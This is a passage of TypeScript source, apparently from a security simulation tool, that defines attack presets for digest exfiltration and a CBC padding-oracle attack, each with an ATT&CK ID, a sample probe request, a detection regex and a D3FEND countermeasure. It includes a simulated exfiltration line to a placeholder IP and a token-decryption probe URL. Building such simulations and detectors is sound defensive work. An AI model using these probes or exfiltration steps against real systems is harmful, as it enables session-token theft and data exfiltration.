    'Exfiltrate MD5 Digest Dump -> 203.0.113.50:443',
    'wasm',
    'D3-ET',
    'Encrypted Tunnels',
    'Enforces encrypted tunnel inspection on ngfw-01 to block cleartext digest exfiltration.',
    true,
    'MD5|Digest|Exfiltrate'
  ),
  'padding-oracle': buildWebBlueprint(
    'padding-oracle',
    'CBC Padding Oracle Attack',
    'T1557',
    'Sends adaptive ciphertext probes to app-prod-01 to decrypt session tokens byte-by-byte.',
    'SSRF',
    'GET /api/v1/decrypt?token=0x4f9a_padding_oracle_probe',
    'padding_oracle|decrypt\\?token',
    'D3-ITF',
    'Inbound Traffic Filtering',
    'Blocks repetitive padding-oracle ciphertext probing at waf-proxy-01.'
  ),
};

export function getAttackTopologyPreset(attackId: string): AttackTopologyPreset {
  return ATTACK_TOPOLOGY_PRESETS[attackId] || ATTACK_TOPOLOGY_PRESETS.sqli;
}
